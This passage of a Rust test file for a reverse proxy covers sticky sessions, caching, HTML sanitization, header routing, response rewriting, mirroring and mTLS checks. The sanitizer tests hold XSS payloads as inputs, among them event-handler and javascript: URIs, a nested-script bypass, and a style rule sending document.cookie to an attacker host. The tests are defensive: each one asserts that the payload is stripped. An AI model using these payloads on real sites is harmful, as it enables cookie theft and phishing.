        "10.0.0.1".to_string(),
    ];
    let config = ProxyConfig::from_store(
        vec![],
        vec![],
        vec![],
        vec![],
        ProxyConfigGlobals {
            trusted_proxy_cidrs: cidrs,
            ..Default::default()
        },
    );
    // Only the valid CIDR and the valid bare IP should be parsed
    assert_eq!(config.trusted_proxies.len(), 2);
}

// ---- Sticky sessions ----

#[test]
fn test_extract_sticky_backend_single_cookie() {
    assert_eq!(
        extract_sticky_backend("LORICA_SRV=abc-123"),
        Some("abc-123")
    );
}

#[test]
fn test_extract_sticky_backend_multiple_cookies() {
    assert_eq!(
        extract_sticky_backend("session=xyz; LORICA_SRV=backend-42; lang=en"),
        Some("backend-42")
    );
}

#[test]
fn test_extract_sticky_backend_absent() {
    assert_eq!(extract_sticky_backend("session=xyz; lang=en"), None);
}

#[test]
fn test_extract_sticky_backend_empty() {
    assert_eq!(extract_sticky_backend(""), None);
}

// ---- Cache Lock ----

#[test]
fn test_cache_lock_static_initializes() {
    let lock: &'static CacheLock = *CACHE_LOCK;
    let _: &'static lorica_cache::lock::CacheKeyLockImpl = lock;
}

// ---- Stale-while-error defaults ----

#[test]
fn test_cache_defaults_accessible() {
    // Verify the CACHE_DEFAULTS_5MIN static compiles and is usable.
    // The stale-while-revalidate (10s) and stale-if-error (60s) values
    // are set inline in the constant definition.
    let _defaults = &CACHE_DEFAULTS_5MIN;
}

// ---- HTML escape ----

#[test]
fn test_escape_html_basic() {
    assert_eq!(escape_html("hello"), "hello");
    assert_eq!(escape_html("<script>"), "&lt;script&gt;");
    assert_eq!(escape_html("a&b"), "a&amp;b");
    assert_eq!(escape_html("\"quoted\""), "&quot;quoted&quot;");
    assert_eq!(escape_html("it's"), "it&#x27;s");
}

#[test]
fn test_escape_html_combined() {
    let input = "<img src=x onerror=\"alert('xss')\">";
    let escaped = escape_html(input);
    assert!(!escaped.contains('<'));
    assert!(!escaped.contains('>'));
    assert!(!escaped.contains('"'));
}

// ---- HTML sanitize ----

#[test]
fn test_sanitize_html_strips_script() {
    let input = "<h1>Error</h1><script>alert('xss')</script><p>Details</p>";
    let sanitized = sanitize_html(input);
    assert!(!sanitized.contains("<script"));
    assert!(!sanitized.contains("alert"));
    assert!(sanitized.contains("<h1>Error</h1>"));
    assert!(sanitized.contains("<p>Details</p>"));
}

#[test]
fn test_sanitize_html_strips_event_handlers() {
    let input = r#"<img src="/x.png" onerror="alert(1)"><div onclick="steal()">"#;
    let sanitized = sanitize_html(input);
    assert!(!sanitized.contains("onerror"));
    assert!(!sanitized.contains("onclick"));
    // ammonia drops the img src when it cannot be resolved to an
    // absolute URL under url_relative=Deny, but the <img> tag itself
    // and <div> structure remain.
    assert!(sanitized.contains("<div"));
}

#[test]
fn test_sanitize_html_strips_javascript_uri() {
    let input = r#"<a href="javascript:alert(1)">click</a>"#;
    let sanitized = sanitize_html(input);
    assert!(!sanitized.contains("javascript:"));
}

#[test]
fn test_sanitize_html_preserves_structural_tags() {
    // Operators may ship a full document; the structural tags must
    // survive so the browser renders a proper page. `{{status}}` and
    // `{{message}}` are literal strings the caller substitutes AFTER
    // sanitization, so they round-trip as-is (treated as text).
    let input = "<html><body><h1>{{status}}</h1><p>{{message}}</p></body></html>";
    let sanitized = sanitize_html(input);
    assert!(sanitized.contains("{{status}}"));
    assert!(sanitized.contains("{{message}}"));
    assert!(sanitized.contains("<h1>"));
    assert!(sanitized.contains("<p>"));
}

#[test]
fn test_sanitize_html_strips_svg_onload_bypass() {
    // Classic regex-bypass pattern: SVG tag with inline event handler.
    // The old 3-pass regex missed this (only matched `on*=` when
    // whitespace-preceded in a specific way). ammonia's DOM walk
    // drops it cleanly.
    let input = r#"<svg onload="alert(1)"><circle r="10"/></svg>"#;
    let sanitized = sanitize_html(input);
    assert!(!sanitized.contains("onload"));
    assert!(!sanitized.contains("alert"));
}

#[test]
fn test_sanitize_html_strips_iframe() {
    let input = r#"<iframe src="https://attacker.example/phish"></iframe><p>ok</p>"#;
    let sanitized = sanitize_html(input);
    assert!(!sanitized.contains("<iframe"));
    assert!(!sanitized.contains("attacker.example"));
    assert!(sanitized.contains("<p>ok</p>"));
}

#[test]
fn test_sanitize_html_strips_object_and_embed() {
    let input = r#"<object data="evil.swf"></object><embed src="evil.swf"/>"#;
    let sanitized = sanitize_html(input);
    assert!(!sanitized.contains("<object"));
    assert!(!sanitized.contains("<embed"));
}

#[test]
fn test_sanitize_html_strips_style_tag() {
    // <style> allows CSS-based exfiltration (background-image:url(...))
    // and on old browsers `expression()`. Not in allow-list.
    let input =
        r#"<style>body { background: url('//attacker/?' + document.cookie) }</style><p>ok</p>"#;
    let sanitized = sanitize_html(input);
    assert!(!sanitized.contains("<style"));
    assert!(!sanitized.contains("attacker"));
    assert!(sanitized.contains("<p>ok</p>"));
}

#[test]
fn test_sanitize_html_strips_link_tag() {
    // <link rel="stylesheet" href="..."> can pull remote CSS that
    // runs `@import` side-effects.
    let input = r#"<link rel="stylesheet" href="https://attacker.example/evil.css"><p>ok</p>"#;
    let sanitized = sanitize_html(input);
    assert!(!sanitized.contains("<link"));
    assert!(!sanitized.contains("attacker"));
    assert!(sanitized.contains("<p>ok</p>"));
}

#[test]
fn test_sanitize_html_strips_meta_refresh() {
    // <meta http-equiv="refresh" content="0;url=..."> is a redirect
    // primitive. Operator should use 3xx + Location instead.
    let input =
        r#"<meta http-equiv="refresh" content="0;url=https://attacker.example/"/><p>ok</p>"#;
    let sanitized = sanitize_html(input);
    assert!(!sanitized.contains("<meta"));
    assert!(!sanitized.contains("refresh"));
    assert!(sanitized.contains("<p>ok</p>"));
}

#[test]
fn test_sanitize_html_rejects_data_uri() {
    // `data:text/html;base64,...` is a classic phishing primitive.
    // url_schemes allow-list rejects it.
    let input = r#"<a href="data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==">click</a>"#;
    let sanitized = sanitize_html(input);
    assert!(!sanitized.contains("data:"));
    assert!(!sanitized.contains("base64"));
}

#[test]
fn test_sanitize_html_rejects_vbscript_uri() {
    let input = r#"<a href="vbscript:msgbox(1)">click</a>"#;
    let sanitized = sanitize_html(input);
    assert!(!sanitized.contains("vbscript:"));
}

#[test]
fn test_sanitize_html_malformed_nested_script_bypass() {
    // Classic regex bypass: nested `<scr<script>ipt>` confuses a
    // non-parsing regex (the inner pair gets stripped, leaving the
    // outer `<script>` reconstructed). ammonia parses through
    // html5ever so no `<script>` tag appears in the output. Residual
    // text fragments ("alert(1)") may survive as plain text, but
    // they are not executable without a surrounding tag.
    let input = r#"<scr<script>ipt>alert(1)</script>"#;
    let sanitized = sanitize_html(input);
    assert!(!sanitized.contains("<script"));
    assert!(!sanitized.contains("</script"));
}

#[test]
fn test_sanitize_html_preserves_mailto() {
    // mailto: is on the scheme allow-list (useful for operator
    // support links).
    let input = r#"<a href="mailto:ops@example.com">contact</a>"#;
    let sanitized = sanitize_html(input);
    assert!(sanitized.contains("mailto:ops@example.com"));
    assert!(sanitized.contains("contact"));
}

#[test]
fn test_sanitize_html_preserves_https_link() {
    let input = r#"<a href="https://example.com/help">docs</a>"#;
    let sanitized = sanitize_html(input);
    assert!(sanitized.contains(r#"href="https://example.com/help""#));
    assert!(sanitized.contains("docs"));
}

#[test]
fn test_sanitize_html_encoded_javascript_bypass() {
    // HTML-encoded `javascript:` (with `&#58;` for colon). A naive
    // string-match regex would not catch this; ammonia decodes the
    // entity during parse before checking schemes.
    let input = r#"<a href="javascript&#58;alert(1)">click</a>"#;
    let sanitized = sanitize_html(input);
    assert!(!sanitized.contains("javascript"));
}

#[test]
fn test_sanitize_html_keeps_no_namespace_switch_nor_comment() {
    // The mutation XSS classes ammonia has fixed (RUSTSEC-2026-0533 the
    // latest) are reached only through an element kept across an HTML /
    // SVG / MathML switch (`math` + a MathML text integration point,
    // `svg` + `foreignObject`), with comments kept. This sanitizer keeps
    // none of them; allowing one puts the error page back in that class.
    let input = "<svg><foreignObject><p>a</p></foreignObject></svg>\
                 <math><mi>b</mi><mtext>c</mtext></math><!--d-->";
    let sanitized = sanitize_html(input);
    for kept in ["<svg", "<foreignObject", "<math", "<mi", "<mtext", "<!--"] {
        assert!(!sanitized.contains(kept), "{kept} survived: {sanitized}");
    }
}

// ---- Basic auth credential cache ----

#[test]
fn test_basic_auth_cache_stores_and_retrieves() {
    let cache: DashMap<String, Instant> = DashMap::new();
    let key = "admin:password\0$argon2id$hash".to_string();
    cache.insert(key.clone(), Instant::now());
    assert!(cache.get(&key).is_some());
    assert!(cache.get(&key).unwrap().elapsed() < Duration::from_secs(1));
}

#[test]
fn test_basic_auth_cache_ttl_expiry() {
    let cache: DashMap<String, Instant> = DashMap::new();
    let key = "admin:password\0$argon2id$hash".to_string();
    // Insert with a timestamp in the past (simulate expired entry)
    cache.insert(key.clone(), Instant::now() - Duration::from_secs(120));
    let ttl = Duration::from_secs(60);
    let is_valid = cache.get(&key).map(|t| t.elapsed() < ttl).unwrap_or(false);
    assert!(
        !is_valid,
        "Entry older than TTL should be considered expired"
    );
}

#[test]
fn test_basic_auth_cache_key_changes_on_password() {
    // Literal-string cache keys: two distinct (credential, hash)
    // pairs must never compare equal, so one credential cannot
    // pass through on a cache slot primed by the other. Prior
    // code used a 64-bit DefaultHasher digest which is vulnerable
    // to birthday collisions at scale.
    let mut key1 = String::new();
    key1.push_str("admin:password1");
    key1.push('\0');
    key1.push_str("$argon2id$hash1");

    let mut key2 = String::new();
    key2.push_str("admin:password2");
    key2.push('\0');
    key2.push_str("$argon2id$hash1");

    assert_ne!(
        key1, key2,
        "Different passwords must produce different cache keys"
    );
}

// ---- Retry on methods filtering ----

#[test]
fn a_route_without_retry_attempts_leaves_the_proxy_fail_safe() {
    let route = make_route("r1", "example.com", "/", true);
    assert_eq!(route_upstream_attempts(&route, "GET"), None);
}

#[test]
fn retry_attempts_counts_retries_after_the_first_attempt() {
    let mut route = make_route("r1", "example.com", "/", true);
    // 0 is "never retry": one attempt, not the proxy's default.
    route.retry_attempts = Some(0);
    assert_eq!(route_upstream_attempts(&route, "GET"), Some(1));
    // N retries are N + 1 attempts.
    route.retry_attempts = Some(2);
    assert_eq!(route_upstream_attempts(&route, "GET"), Some(3));
    // An empty method list lists every method.
    assert_eq!(route_upstream_attempts(&route, "POST"), Some(3));
}

#[test]
fn a_method_the_route_does_not_list_is_never_retried() {
    let mut route = make_route("r1", "example.com", "/", true);
    route.retry_attempts = Some(2);
    route.retry_on_methods = vec!["GET".to_string(), "head".to_string()];
    // Not listed: one attempt, not the proxy's default.
    assert_eq!(route_upstream_attempts(&route, "POST"), Some(1));
    assert_eq!(route_upstream_attempts(&route, "GET"), Some(3));
    assert_eq!(route_upstream_attempts(&route, "HEAD"), Some(3));
}

// ---- Stale cache config per route ----

#[test]
fn test_stale_config_defaults() {
    let route = make_route("r1", "example.com", "/", true);
    assert_eq!(route.stale_while_revalidate_s, 10);
    assert_eq!(route.stale_if_error_s, 60);
}

#[test]
fn test_stale_config_custom_values() {
    let mut route = make_route("r1", "example.com", "/", true);
    route.stale_while_revalidate_s = 30;
    route.stale_if_error_s = 300;
    assert_eq!(route.stale_while_revalidate_s, 30);
    assert_eq!(route.stale_if_error_s, 300);
}

#[test]
fn test_stale_config_zero_disables() {
    let mut route = make_route("r1", "example.com", "/", true);
    route.stale_while_revalidate_s = 0;
    route.stale_if_error_s = 0;
    assert_eq!(route.stale_while_revalidate_s as u32, 0);
    assert_eq!(route.stale_if_error_s as u32, 0);
}

// ---- Header-based routing ----

fn mk_backend_with_id(id: &str) -> Backend {
    let mut b = make_backend(id, &format!("10.0.0.{}:80", id.as_bytes()[0]));
    b.id = id.to_string();
    b
}

#[test]
fn test_header_rule_exact_match() {
    use lorica_config::models::{HeaderMatchType, HeaderRule};
    let rule = HeaderRule {
        header_name: "X-Tenant".into(),
        match_type: HeaderMatchType::Exact,
        value: "acme".into(),
        backend_ids: vec![],
    };
    assert!(rule.matches("acme", |_| false));
    assert!(!rule.matches("Acme", |_| false)); // case-sensitive on value
    assert!(!rule.matches("acmeco", |_| false));
    assert!(!rule.matches("", |_| false));
}

#[test]
fn test_header_rule_prefix_match() {
    use lorica_config::models::{HeaderMatchType, HeaderRule};
    let rule = HeaderRule {
        header_name: "X-Version".into(),
        match_type: HeaderMatchType::Prefix,
        value: "v2".into(),
        backend_ids: vec![],
    };
    assert!(rule.matches("v2", |_| false));
    assert!(rule.matches("v2.1.3", |_| false));
    assert!(!rule.matches("v1.9", |_| false));
}

#[test]
fn test_header_rule_regex_closure() {
    use lorica_config::models::{HeaderMatchType, HeaderRule};
    let rule = HeaderRule {
        header_name: "User-Agent".into(),
        match_type: HeaderMatchType::Regex,
        value: r"^Mozilla/.*Chrome".into(),
        backend_ids: vec![],
    };
    let re = regex::Regex::new(&rule.value).unwrap();
    assert!(rule.matches("Mozilla/5.0 ... Chrome/120", |v| re.is_match(v)));
    assert!(!rule.matches("curl/8.0", |v| re.is_match(v)));
    // Closure never called for Exact/Prefix types: `|_| panic!()`
    // would be tempting but verify by constructing a non-panic closure
    // and swapping the match_type.
    let mut exact = rule.clone();
    exact.match_type = HeaderMatchType::Exact;
    exact.value = "curl/8.0".into();
    assert!(exact.matches("curl/8.0", |_| panic!("closure must not run for Exact")));
}

#[test]
fn test_match_header_rule_backends_case_insensitive_header_lookup() {
    use lorica_config::models::{HeaderMatchType, HeaderRule};
    // Header names are compared case-insensitively per RFC 7230; we
    // rely on http::HeaderMap's canonical lookup, but the lookup key
    // we pass in is the operator's raw string. Verify the contract.
    let rules = vec![HeaderRule {
        header_name: "X-Tenant".into(),
        match_type: HeaderMatchType::Exact,
        value: "acme".into(),
        backend_ids: vec!["b1".into()],
    }];
    let regexes: Vec<Option<Arc<regex::Regex>>> = vec![None];
    let backends: Vec<Option<Vec<Backend>>> = vec![Some(vec![mk_backend_with_id("b1")])];

    // Request uses lowercase header name; must still match.
    let headers = hmap(&[("x-tenant", "acme")]);
    assert!(match_header_rule_backends(&rules, &regexes, &backends, &headers).is_some());

    // Request uses different case; still matches.
    let headers2 = hmap(&[("X-TENANT", "acme")]);
    assert!(match_header_rule_backends(&rules, &regexes, &backends, &headers2).is_some());
}

#[test]
fn test_match_header_rule_backends_first_match_wins() {
    use lorica_config::models::{HeaderMatchType, HeaderRule};
    let rules = vec![
        HeaderRule {
            header_name: "X-Version".into(),
            match_type: HeaderMatchType::Prefix,
            value: "v2".into(),
            backend_ids: vec!["v2".into()],
        },
        HeaderRule {
            header_name: "X-Version".into(),
            match_type: HeaderMatchType::Prefix,
            value: "v".into(), // would also match "v2..." but comes second
            backend_ids: vec!["fallback".into()],
        },
    ];
    let regexes = vec![None, None];
    let backends = vec![
        Some(vec![mk_backend_with_id("v2")]),
        Some(vec![mk_backend_with_id("fallback")]),
    ];
    let headers = hmap(&[("x-version", "v2.3")]);
    let result = match_header_rule_backends(&rules, &regexes, &backends, &headers)
        .expect("should match first rule");
    assert_eq!(result.len(), 1);
    assert_eq!(result[0].id, "v2");
}

#[test]
fn test_match_header_rule_backends_missing_header_skips_rule() {
    use lorica_config::models::{HeaderMatchType, HeaderRule};
    // Exact match on a header that isn't present must not match
    // (otherwise a rule `value=""` would match absence).
    let rules = vec![HeaderRule {
        header_name: "X-Tenant".into(),
        match_type: HeaderMatchType::Exact,
        value: "acme".into(),
        backend_ids: vec!["b1".into()],
    }];
    let regexes = vec![None];
    let backends = vec![Some(vec![mk_backend_with_id("b1")])];
    let headers = hmap(&[]);
    assert!(match_header_rule_backends(&rules, &regexes, &backends, &headers).is_none());
}

#[test]
fn test_match_header_rule_backends_match_without_override_returns_none() {
    use lorica_config::models::{HeaderMatchType, HeaderRule};
    // A rule that matches but has no backend_ids means "match but use
    // route defaults" - caller must not set matched_backends.
    let rules = vec![HeaderRule {
        header_name: "X-Flag".into(),
        match_type: HeaderMatchType::Exact,
        value: "on".into(),
        backend_ids: vec![],
    }];
    let regexes = vec![None];
    let backends: Vec<Option<Vec<Backend>>> = vec![None];
    let headers = hmap(&[("x-flag", "on")]);
    assert!(match_header_rule_backends(&rules, &regexes, &backends, &headers).is_none());
}

#[test]
fn test_match_header_rule_backends_regex_rule_without_compiled_is_fail_closed() {
    use lorica_config::models::{HeaderMatchType, HeaderRule};
    // Regex failed to compile at load time -> regexes[i] = None. The
    // rule must NOT match (fail closed) so a broken regex doesn't
    // send traffic to the wrong backend.
    let rules = vec![HeaderRule {
        header_name: "X-Tenant".into(),
        match_type: HeaderMatchType::Regex,
        value: "(unclosed".into(),
        backend_ids: vec!["b1".into()],
    }];
    let regexes: Vec<Option<Arc<regex::Regex>>> = vec![None];
    let backends = vec![Some(vec![mk_backend_with_id("b1")])];
    let headers = hmap(&[("x-tenant", "anything")]);
    assert!(match_header_rule_backends(&rules, &regexes, &backends, &headers).is_none());
}

// ---- Response body rewriting ----

fn rewrite_rule(
    pattern: &str,
    replacement: &str,
    is_regex: bool,
    max: Option<u32>,
) -> lorica_config::models::ResponseRewriteRule {
    lorica_config::models::ResponseRewriteRule {
        pattern: pattern.into(),
        replacement: replacement.into(),
        is_regex,
        max_replacements: max,
    }
}

fn compile(
    rules: Vec<lorica_config::models::ResponseRewriteRule>,
) -> Vec<Option<CompiledRewriteRule>> {
    rules
        .iter()
        .enumerate()
        .map(|(i, r)| compile_rewrite_rule(r, "test-route", i))
        .collect()
}

#[test]
fn test_apply_response_rewrites_literal_single_match() {
    let rules = compile(vec![rewrite_rule(
        "internal.svc",
        "api.example.com",
        false,
        None,
    )]);
    let body = b"GET http://internal.svc/path HTTP/1.1";
    let out = apply_response_rewrites(body, &rules);
    assert_eq!(out, b"GET http://api.example.com/path HTTP/1.1");
}

#[test]
fn test_apply_response_rewrites_literal_multiple_matches() {
    let rules = compile(vec![rewrite_rule("cat", "dog", false, None)]);
    let body = b"cat sat on a cat mat";
    let out = apply_response_rewrites(body, &rules);
    assert_eq!(out, b"dog sat on a dog mat");
}

#[test]
fn test_apply_response_rewrites_literal_no_match_leaves_body_intact() {
    let rules = compile(vec![rewrite_rule("needle", "yarn", false, None)]);
    let body = b"haystack without any n33dle";
    let out = apply_response_rewrites(body, &rules);
    assert_eq!(out, body);
}

#[test]
fn test_apply_response_rewrites_regex_substitution() {
    // Redact numbers.
    let rules = compile(vec![rewrite_rule(r"\d+", "***", true, None)]);
    let body = b"account 12345 balance 67";
    let out = apply_response_rewrites(body, &rules);
    assert_eq!(out, b"account *** balance ***");
}

#[test]
fn test_apply_response_rewrites_regex_with_capture_groups() {
    // regex::bytes::Regex supports $N substitution.
    let rules = compile(vec![rewrite_rule(r"v(\d+)", r"version-$1", true, None)]);
    let body = b"upgrade from v1 to v22";
    let out = apply_response_rewrites(body, &rules);
    assert_eq!(out, b"upgrade from version-1 to version-22");
}

#[test]
fn test_apply_response_rewrites_max_replacements_caps_substitutions() {
    let rules = compile(vec![rewrite_rule("a", "X", false, Some(3))]);
    let body = b"aaaaaaaaaa"; // 10 a's
    let out = apply_response_rewrites(body, &rules);
    assert_eq!(out, b"XXXaaaaaaa", "only first 3 should be rewritten");
}

#[test]
fn test_apply_response_rewrites_rules_compose_in_order() {
    // Rule 1 produces text rule 2 then consumes.
    let rules = compile(vec![
        rewrite_rule("alpha", "beta", false, None),
        rewrite_rule("beta", "gamma", false, None),
    ]);
    let body = b"alpha and beta walk in";
    let out = apply_response_rewrites(body, &rules);
    // alpha -> beta first, then both "beta"s -> gamma
    assert_eq!(out, b"gamma and gamma walk in");
}

#[test]
fn test_apply_response_rewrites_invalid_regex_is_skipped() {
    // Compile fails; rule yields None; apply treats as no-op.
    let cfg_rules = vec![
        rewrite_rule("(unclosed", "x", true, None),
        rewrite_rule("good", "ok", false, None),
    ];
    let compiled = compile(cfg_rules);
    assert!(compiled[0].is_none(), "bad regex must yield None");
    assert!(compiled[1].is_some());

    let body = b"good and (unclosed";
    let out = apply_response_rewrites(body, &compiled);
    // Only the "good" rule applied; "(unclosed" is literal in the
    // body and the broken rule is skipped.
    assert_eq!(out, b"ok and (unclosed");
}

#[test]
fn test_apply_response_rewrites_binary_safe_on_non_utf8() {
    // Invalid UTF-8 bytes with a literal ASCII marker in the middle.
    // The rewrite must operate on bytes, not strings, so the non-
    // UTF-8 bytes pass through untouched.
    let rules = compile(vec![rewrite_rule("mark", "MARK", false, None)]);
    let mut body: Vec<u8> = vec![0xFF, 0xFE, 0x00];
    body.extend_from_slice(b"mark");
    body.extend_from_slice(&[0xFF, 0xFE]);
    let out = apply_response_rewrites(&body, &rules);
    let expected: Vec<u8> = {
        let mut v = vec![0xFF, 0xFE, 0x00];
        v.extend_from_slice(b"MARK");
        v.extend_from_slice(&[0xFF, 0xFE]);
        v
    };
    assert_eq!(out, expected);
}

fn rewrite_cfg(prefixes: Vec<&str>) -> lorica_config::models::ResponseRewriteConfig {
    lorica_config::models::ResponseRewriteConfig {
        rules: vec![],
        max_body_bytes: 1024,
        content_type_prefixes: prefixes.into_iter().map(String::from).collect(),
    }
}

#[test]
fn test_should_rewrite_response_default_text_prefix() {
    let cfg = rewrite_cfg(vec![]); // empty -> default to "text/"
    assert!(should_rewrite_response(&cfg, "text/html", ""));
    assert!(should_rewrite_response(
        &cfg,
        "text/plain; charset=utf-8",
        ""
    ));
    assert!(!should_rewrite_response(&cfg, "application/json", ""));
}

#[test]
fn test_should_rewrite_response_explicit_prefixes() {
    let cfg = rewrite_cfg(vec!["application/json", "application/xml"]);
    assert!(should_rewrite_response(&cfg, "application/json", ""));
    assert!(should_rewrite_response(&cfg, "application/xml", ""));
    assert!(!should_rewrite_response(&cfg, "text/html", ""));
}

#[test]
fn test_should_rewrite_response_skips_compressed_content() {
    let cfg = rewrite_cfg(vec!["text/"]);
    assert!(!should_rewrite_response(&cfg, "text/html", "gzip"));
    assert!(!should_rewrite_response(&cfg, "text/html", "br"));
    // `identity` is explicitly NOT compressed.
    assert!(should_rewrite_response(&cfg, "text/html", "identity"));
    // Empty / missing encoding ok too.
    assert!(should_rewrite_response(&cfg, "text/html", ""));
    assert!(should_rewrite_response(&cfg, "text/html", "   "));
}

#[test]
fn test_should_rewrite_response_case_insensitive_content_type() {
    let cfg = rewrite_cfg(vec!["text/"]);
    assert!(should_rewrite_response(&cfg, "TEXT/HTML", ""));
    assert!(should_rewrite_response(&cfg, "Text/Plain", ""));
}

// Regression pin (v1.5.5): stream-by-design content-types are
// unconditionally bypassed by `should_rewrite_response`, even when
// the operator's prefix list (or the empty-list `text/` default) would
// otherwise match. Buffering an SSE long-poll holds every chunk hostage
// until upstream closes - on a never-closing event stream, the client
// receives nothing. Same shape for multipart server-push (MJPEG) and
// gRPC framing where rewrites would corrupt the wire format outright.
#[test]
fn test_should_rewrite_response_skips_sse_with_default_text_prefix() {
    // Default empty prefix list expands to `["text/"]` which matches
    // `text/event-stream`. The hard bypass must override that match.
    let cfg = rewrite_cfg(vec![]);
    assert!(!should_rewrite_response(&cfg, "text/event-stream", ""));
    assert!(!should_rewrite_response(
        &cfg,
        "text/event-stream; charset=utf-8",
        ""
    ));
    assert!(!should_rewrite_response(&cfg, "TEXT/EVENT-STREAM", ""));
}

#[test]
fn test_should_rewrite_response_skips_sse_even_when_operator_opts_in() {
    // Defence in depth: if an operator explicitly lists
    // `text/event-stream` (e.g. as part of a `text/` family), the
    // bypass still wins. Opt-in to a protocol-breaking bug is not
    // a feature we offer.
    let cfg = rewrite_cfg(vec!["text/event-stream"]);
    assert!(!should_rewrite_response(&cfg, "text/event-stream", ""));
}

#[test]
fn test_should_rewrite_response_skips_multipart_x_mixed_replace() {
    let cfg = rewrite_cfg(vec![]);
    assert!(!should_rewrite_response(
        &cfg,
        "multipart/x-mixed-replace",
        ""
    ));
    assert!(!should_rewrite_response(
        &cfg,
        "multipart/x-mixed-replace; boundary=frame",
        ""
    ));
}

#[test]
fn test_should_rewrite_response_skips_grpc_family() {
    // Operator-configured `application/` prefix would otherwise match
    // `application/grpc` and corrupt the length-prefixed framing.
    let cfg = rewrite_cfg(vec!["application/"]);
    assert!(!should_rewrite_response(&cfg, "application/grpc", ""));
    assert!(!should_rewrite_response(&cfg, "application/grpc-web", ""));
    assert!(!should_rewrite_response(
        &cfg,
        "application/grpc-web-text",
        ""
    ));
    assert!(!should_rewrite_response(&cfg, "application/grpc+proto", ""));
    // Regular JSON on the same prefix list is still rewritten.
    assert!(should_rewrite_response(&cfg, "application/json", ""));
}

// ---- Request mirroring ----

#[test]
fn test_mirror_sample_hit_zero_always_false() {
    for i in 0..1000 {
        let id = format!("r-{i}");
        assert!(!mirror_sample_hit(&id, 0));
    }
}

#[test]
fn test_mirror_sample_hit_hundred_always_true() {
    for i in 0..1000 {
        let id = format!("r-{i}");
        assert!(mirror_sample_hit(&id, 100));
    }
}

#[test]
fn test_mirror_sample_hit_is_deterministic() {
    let id = "req-abc-123";
    let a = mirror_sample_hit(id, 25);
    for _ in 0..100 {
        assert_eq!(a, mirror_sample_hit(id, 25));
    }
}

#[test]
fn test_mirror_sample_hit_distribution_roughly_uniform() {
    // 20% sample over 1000 distinct request IDs should land in a
    // wide ±7% window; a broken hash would fail dramatically.
    let mut hits = 0u32;
    for i in 0..1000u32 {
        let id = format!("req-{i:08}");
        if mirror_sample_hit(&id, 20) {
            hits += 1;
        }
    }
    let pct = hits as f64 / 1000.0 * 100.0;
    assert!(
        (13.0..=27.0).contains(&pct),
        "20% mirror sample landed at {pct:.1}%, hash distribution bug?"
    );
}

#[test]
fn test_build_mirror_url_bare_host() {
    assert_eq!(
        build_mirror_url("10.0.0.1:8080", "/api/v1?x=1"),
        Some("http://10.0.0.1:8080/api/v1?x=1".to_string())
    );
}

#[test]
fn test_build_mirror_url_full_url() {
    assert_eq!(
        build_mirror_url("https://shadow.example.com", "/foo"),
        Some("https://shadow.example.com/foo".to_string())
    );
}

// ---- evaluate_mtls ----

fn enforcer(required: bool, orgs: Vec<&str>) -> MtlsEnforcer {
    MtlsEnforcer {
        required,
        allowed_organizations: orgs.into_iter().map(String::from).collect(),
        client_verifier: None,
    }
}

fn orgs(list: &[&str]) -> Vec<String> {
    list.iter().map(|o| o.to_string()).collect()
}

fn verified(organizations: &[String]) -> RouteClientCert<'_> {
    RouteClientCert::Verified { organizations }
}

#[test]
fn test_evaluate_mtls_allowlist_never_matches_joined_organizations() {
    // `O=Ac, O=me` is two organizations, neither of them `Acme`.
    assert_eq!(
        evaluate_mtls(
            &enforcer(true, vec!["Acme"]),
            verified(&orgs(&["Ac", "me"]))
        ),
        Some(495)
    );
}

#[test]
fn test_evaluate_mtls_allowlist_matches_any_one_of_several_organizations() {
    let corp = orgs(&["Acme", "Corp"]);
    assert_eq!(
        evaluate_mtls(&enforcer(true, vec!["Corp"]), verified(&corp)),
        None
    );
    assert_eq!(
        evaluate_mtls(&enforcer(true, vec!["Acme"]), verified(&corp)),
        None
    );
    assert_eq!(
        evaluate_mtls(&enforcer(true, vec!["AcmeCorp"]), verified(&corp)),
        Some(495)
    );
}

#[test]
fn test_evaluate_mtls_required_no_cert_denies_496() {
    // required = true with an absent client cert is the canonical
    // zero-trust denial. 496 matches Nginx's reserved status.
    assert_eq!(
        evaluate_mtls(&enforcer(true, vec![]), RouteClientCert::Absent),
        Some(496)
    );
}

#[test]
fn test_evaluate_mtls_required_with_cert_and_empty_allowlist_passes() {
    // Allowlist empty = trust the chain verifier. Any verified
    // cert passes.
    assert_eq!(
        evaluate_mtls(&enforcer(true, vec![]), verified(&orgs(&["Acme Corp"]))),
        None
    );
}

#[test]
fn test_evaluate_mtls_optional_no_cert_passes() {
    // required = false is the opportunistic mode: a missing cert
    // is allowed through to the upstream.
    assert_eq!(
        evaluate_mtls(&enforcer(false, vec![]), RouteClientCert::Absent),
        None
    );
}

#[test]
fn test_evaluate_mtls_allowlist_match_passes() {
    assert_eq!(
        evaluate_mtls(
            &enforcer(true, vec!["Acme", "Beta"]),
            verified(&orgs(&["Acme"]))
        ),
        None
    );
}

#[test]
fn test_evaluate_mtls_allowlist_miss_denies_495() {
    // Cert chains to the CA but the subject O= isn't on the
    // allowlist - 495 ("SSL certificate error") is the right
    // status code.
    assert_eq!(
        evaluate_mtls(&enforcer(true, vec!["Acme"]), verified(&orgs(&["Gamma"]))),
        Some(495)
    );
}

#[test]
fn test_evaluate_mtls_allowlist_miss_denies_even_when_not_required() {
    // Opportunistic + allowlist is still enforcing: if a verified
    // cert is presented but doesn't match, deny.
    assert_eq!(
        evaluate_mtls(&enforcer(false, vec!["Acme"]), verified(&orgs(&["Gamma"]))),
        Some(495)
    );
}

#[test]
fn test_evaluate_mtls_allowlist_is_case_sensitive() {
    // Exact match, no case folding. Organization strings come
    // from the X.509 subject verbatim.
    assert_eq!(
        evaluate_mtls(&enforcer(true, vec!["Acme"]), verified(&orgs(&["acme"]))),
        Some(495)
    );
}

#[test]
fn test_evaluate_mtls_empty_org_on_cert_fails_non_empty_allowlist() {
    // Verified cert without an O= field (no organizations per the
    // route_client_cert contract) vs a non-empty allowlist: nothing
    // matches, so deny.
    assert_eq!(
        evaluate_mtls(&enforcer(true, vec!["Acme"]), verified(&[])),
        Some(495)
    );
}

// ---- route_client_cert: per-route chain verification ----
//
// Two CAs as on a listener serving two mTLS routes: the listener trusts
// both, so a digest carrying either CA's leaf is what reaches the proxy
// layer. Each route must judge it against its own CA only.

fn init_mtls_crypto() {
    use std::sync::Once;
    static ONCE: Once = Once::new();
    ONCE.call_once(|| {
        let _ = rustls::crypto::aws_lc_rs::default_provider().install_default();
    });
}

struct MtlsTestCa {
    pem: String,
    issuer: rcgen::Issuer<'static, rcgen::KeyPair>,
}

fn mtls_test_ca(cn: &str) -> MtlsTestCa {
    let mut params = rcgen::CertificateParams::new(Vec::new()).unwrap();
